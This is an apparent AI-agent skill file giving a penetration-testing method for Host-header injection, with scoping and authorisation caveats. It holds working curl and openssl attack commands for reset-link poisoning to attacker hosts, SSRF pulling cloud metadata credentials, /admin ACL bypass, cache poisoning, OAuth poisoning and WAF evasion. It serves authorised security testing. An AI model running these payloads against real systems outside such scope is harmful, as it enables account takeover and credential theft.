---
name: hunt-host-header
description: 'Hunts HTTP Host-header injection on web applications and APIs — any place the
  server trusts the request Host / X-Forwarded-Host to build a URL, route upstream, or key a
  cache. Covers password-reset poisoning (Host / X-Forwarded-Host rewrites the reset link in
  the victim email), routing-based SSRF (front-end proxy uses Host to pick the upstream →
  169.254.169.254 / metadata.google.internal / internal services), path-override SSRF / ACL
  bypass (X-Original-URL, X-Rewrite-URL reach blocked /admin), web-cache poisoning via an
  unkeyed Host (reflected X-Forwarded-Host served to other users), web-cache deception, OAuth/
  OIDC redirect poisoning, virtual-host confusion, and the duplicate-Host / absolute-request-URI
  bypasses. Includes header-discovery sweeps (Param Miner, X-Host / X-Forwarded-Server /
  Forwarded). Use when testing whether the Host header is reflected, hunting reset-link
  poisoning, reaching cloud metadata through a routing proxy, or bypassing an edge path filter.
  Activates for forgot-password / reset endpoints, X-Forwarded-Host reflection, absolute URLs in
  responses or emails, and Vary/cache-key analysis.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- host-header-injection
- web-application
- password-reset-poisoning
- X-Forwarded-Host
- routing-SSRF
- cache-poisoning
- web-cache-deception
- X-Original-URL
- bug-bounty
- ATT&CK-T1190
- OWASP-A03
- OWASP-A05
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
- T1557
owasp:
- A03:2021-Injection
- A05:2021-Security-Misconfiguration
related_skills:
- hunt-cache-poison
- hunt-ssrf
- hunt-open-redirect
---
# Hunt: HTTP Host Header Injection

## When to Use

Use this skill when the application trusts the request `Host` (or `X-Forwarded-Host` and
friends) for anything security-relevant: building absolute links in emails/responses, routing
to an upstream, enforcing an ACL, or as part of a cache key. The bug is that the Host is
client-controlled — if the server reflects it into a victim-affecting sink, you control that
sink.

Every feature that emits an absolute URL it didn't hard-code is a candidate. Priority targets:

- **Password-reset / email-verification** flows that build the link from the Host → highest value
- Front-end proxies/load balancers that pick the **upstream from the Host** → routing SSRF
- Edge ACLs that can be bypassed with **X-Original-URL / X-Rewrite-URL** → reach `/admin`
- Responses that reflect `X-Forwarded-Host` into canonical/redirect/CSP/`<script src>` and are
  **cached on a shared key** → cache poisoning (pairs with hunt-cache-poison)
- **OAuth/OIDC** authorize endpoints and `.well-known/openid-configuration`

**Authorization:** only test targets covered by an explicit, written engagement scope. Reset
poisoning sends a real email containing a link to infrastructure you control — use **your own
test account** as the victim, point the Host at a collaborator domain you own, and never trigger
resets for third-party users. Confirm the host and any cloud account are in scope.

## Prerequisites

- A proxy (Burp/ZAP) and `curl`/`openssl s_client` to set arbitrary `Host` and add duplicate
  headers that browsers won't.
- An OOB domain you control (Burp Collaborator / interactsh) to capture poisoned reset links and
  routing-SSRF callbacks.
- A test account on the target whose reset email you can read.
- **Param Miner** (Burp extension) for unkeyed-header discovery.

## The Sink Gate (read first — non-negotiable)

**A reflected Host is not impact. The poisoned value landing in a victim-affecting sink is.**
This is the grounding discipline: reflection only proves the value travels — assert a finding
only when the rewritten host reaches a reset email, a cached response served to others, or a
metadata/internal response.

**NOT confirmation:**
- `X-Forwarded-Host: evil.com` appears in *your own* response body — that is reflection, not yet
  impact.
- A reset request returns `200` — you must read the email and see the attacker host in the link.
- A different status for `Host: 169.254.169.254` — could be a vhost 404, not a fetch.

**IS confirmation:**
- The **reset email in your test inbox** contains a link to your attacker host (token included).
- A **second, clean request** (no injected header, different IP/incognito) returns the poisoned
  value — proving it was cached and served to others.
- The routing-SSRF response carries **actual metadata/internal content** (or a confirmed OOB
  callback from the server).

**Workflow:** reflect → trace the value to its sink → prove the sink hits a victim (email body,
clean second fetch, metadata content). Reflection alone ⇒ Low; retract any impact claim without a
proven sink.

## Workflow

### Step 1 — Find where the Host is reflected
Map features that emit absolute URLs: reset/verify emails, redirects, canonical tags, `<script
src>`, CSP, OAuth metadata. Probe reflection with a unique canary and a cache-buster so you
don't poison a shared key while testing:
```bash
TARGET=target.com
curl -s "https://$TARGET/?cb=$RANDOM" -H "X-Forwarded-Host: canary-$RANDOM.example" | grep -i canary
```
Header candidates to sweep (Param Miner automates this):
```
Host   X-Forwarded-Host   X-Host   X-Forwarded-Server   X-HTTP-Host-Override
Forwarded: host=evil.com   X-Original-URL   X-Rewrite-URL   X-Override-URL
```

### Step 2 — Password-reset poisoning
Trigger a reset for **your own** test account while overriding the Host, then read the email:
```bash
# Override via Host
curl -sk -X POST "https://$TARGET/forgot-password" \
  -H "Host: evil.collab.example" \
  -d 'email=test@target.com'

# Override via X-Forwarded-Host (when the front-end forwards it)
curl -sk -X POST "https://$TARGET/forgot-password" \
  -H "Host: $TARGET" -H "X-Forwarded-Host: evil.collab.example" \
  -d 'email=test@target.com'

# Duplicate-Host smuggle (some stacks use the second Host) — raw request via openssl
printf 'POST /forgot-password HTTP/1.1\r\nHost: %s\r\nHost: evil.collab.example\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 22\r\n\r\nemail=test@target.com' \
  "$TARGET" | openssl s_client -quiet -connect "$TARGET:443"
```
**Confirmation (Sink Gate):** the reset link in the delivered email points at `evil.collab.example`
and includes the token — capture it on click via your collaborator.

### Step 3 — Routing-based SSRF (proxy keys upstream off Host)
When a front-end proxy chooses the backend from the Host, redirect it inward:
```bash
curl -sk "https://$TARGET/latest/meta-data/iam/security-credentials/" -H "Host: 169.254.169.254"
curl -sk "https://$TARGET/computeMetadata/v1/instance/service-accounts/default/token" \
  -H "Host: metadata.google.internal" -H "Metadata-Flavor: Google"
curl -sk "https://$TARGET/" -H "Host: internal-admin.svc.cluster.local"
```
Confirmation: the response carries real metadata/internal content (not an echo). See hunt-ssrf
for the metadata/credential follow-through.

### Step 4 — Path-override SSRF / ACL bypass
IIS/ASP.NET and some gateways honor app-layer URL overrides that the edge filter never saw:
```bash
curl -sk "https://$TARGET/" -H "Host: $TARGET" -H "X-Original-URL: /admin"
curl -sk "https://$TARGET/" -H "Host: $TARGET" -H "X-Rewrite-URL: /internal/metrics"
```
This operates at the application layer; do not combine it with routing-SSRF Host swaps in the
same request (different layers, conflicting effects).

### Step 5 — Cache poisoning via unkeyed Host
If `X-Forwarded-Host` is reflected **and** the response is cached without `Vary` on that header,
poison it and prove a clean fetch returns the payload:
```bash
URL="https://$TARGET/"
curl -sI "$URL?cb=$RANDOM" | grep -iE "cache-control|cf-cache-status|age|vary"   # is it cached? is the header keyed?
curl -s "$URL" -H "X-Forwarded-Host: evilcdn.example" >/dev/null                  # send poison
curl -s "$URL" | grep -i "evilcdn.example"                                        # clean fetch returns it => poisoned
```
**Critical:** if the `Vary` response header lists the injected header, the input is keyed and not
poisonable. Hand the full cache mechanics to hunt-cache-poison.

### Step 6 — OAuth / OIDC poisoning
```bash
curl -sk "https://$TARGET/oauth/authorize?client_id=app&redirect_uri=https://$TARGET/cb" \
  -H "Host: evil.com" | grep -iE "redirect|location"
curl -sk "https://$TARGET/.well-known/openid-configuration" \
  -H "X-Forwarded-Host: evil.com" | grep -iE "issuer|authorization_endpoint"
```
A poisoned `issuer`/`authorization_endpoint` or a redirect to `evil.com` can seed token theft.

### Step 7 — Header-discovery sweep
Run Param Miner's "Guess headers" to surface unkeyed cache-affecting / routing headers
automatically, then re-test Steps 2-6 with any hits. WAF-evasion variants: case (`x-forwarded-host`),
encoding (`evil%2ecom`), and the `Forwarded: host=evil.com` form.

## Payload / Bypass Reference

```
# Reset poison        Host: evil.com  |  X-Forwarded-Host: evil.com  |  duplicate Host: header
# Routing SSRF        Host: 169.254.169.254  |  Host: metadata.google.internal (+Metadata-Flavor: Google)
# Path override       X-Original-URL: /admin   X-Rewrite-URL: /internal/metrics
# Cache poison        X-Forwarded-Host reflected + no Vary on it → clean fetch returns payload
# OAuth poison        Host: evil.com on /oauth/authorize and /.well-known/openid-configuration
# WAF evasion         x-forwarded-host (case) · evil%2ecom (encode) · Forwarded: host=evil.com
# Header candidates   X-Host  X-Forwarded-Server  X-HTTP-Host-Override  X-Override-URL
```

Severity guide: reset token captured via poisoned email / routing SSRF → metadata creds =
**Critical**; proven shared-cache poisoning / path-override reaching `/admin` = **High**;
reflected header only, uncacheable = **Low**.

## Validation Gate (before reporting)

Confirm all three — this is the grounding gate that separates a finding from a guess:

1. **What can the attacker do now?** Show the poisoned value in its sink: an attacker-host reset
   link in a real email, a clean second-client fetch returning the payload, or actual
   metadata/internal content. Reflection in your own response is not impact.
2. **What does the victim lose?** Account takeover via reset-link interception? Cloud credentials
   via routing SSRF? Mass cache poisoning across a CDN edge? If only "my own response echoes the
   header," severity is Low — say so.
3. **Reproducible in 10 minutes from scratch?** Endpoint live, header still reflected/honored,
   email/cache effect repeatable from a second client, and a second person can follow the steps.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Host header injection** | Trusting the client-controlled `Host`/`X-Forwarded-Host` in a security-relevant sink |
| **Reset poisoning** | Rewriting the Host so a password-reset email links to attacker infrastructure |
| **Routing SSRF** | A proxy selecting the upstream from the Host, letting `Host: 169.254.169.254` reach metadata |
| **Path override** | `X-Original-URL`/`X-Rewrite-URL` changing the app-layer path after the edge ACL ran |
| **Unkeyed input** | An input that changes the response but is absent from the cache key (poisonable) |
| **Vary** | The response header that declares which request headers are part of the cache key |

## Tools & Systems

- **Burp / ZAP** — reflect-and-trace the Host across responses and emails
- **curl / openssl s_client** — set arbitrary and duplicate `Host` headers browsers won't send
- **Burp Param Miner** — discover unkeyed cache-affecting / routing headers automatically
- **Burp Collaborator / interactsh** — capture poisoned reset links and routing-SSRF callbacks

## Common Pitfalls

- **Calling reflection a finding.** `X-Forwarded-Host` echoed in your own response is the start,
  not the end — trace it to an email, a cached response, or a metadata fetch (Sink Gate).
- **Ignoring `Vary`.** If the injected header is in `Vary`, it's keyed and the cache won't serve
  it to others — no poisoning.
- **Resetting other people's accounts.** Only poison resets for your own test account; the email
  goes to a real inbox.
- **Confusing the two SSRF layers.** Routing SSRF (Host → upstream) and path-override
  (`X-Original-URL`) act at different layers — test them separately.
- **Trusting a status-code delta.** A different code for an internal Host can be a vhost 404, not
  a fetch — require real internal content or an OOB hit.

## Related Skills & Chains

- **hunt-cache-poison** — when a reflected Host is cached on a shared key, that skill carries the
  full cache-key probing, web-cache-deception, and blast-radius proof.
- **hunt-ssrf** — routing-based Host SSRF reaches cloud metadata and internal services; hunt-ssrf
  covers the credential/internal follow-through and OOB confirmation.
- **hunt-open-redirect** — a Host-poisoned redirect or OAuth `redirect_uri` feeds the open-redirect
  → token-theft chain.
- Pairs with Hannibal's recon dorks that surface `forgot-password`/`reset` and OAuth endpoints;
  this skill confirms and weaponizes the Host trust.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. Methodology synthesized from public bug-bounty
disclosures (PortSwigger / James Kettle research); see the source repo for the full report
citations.*
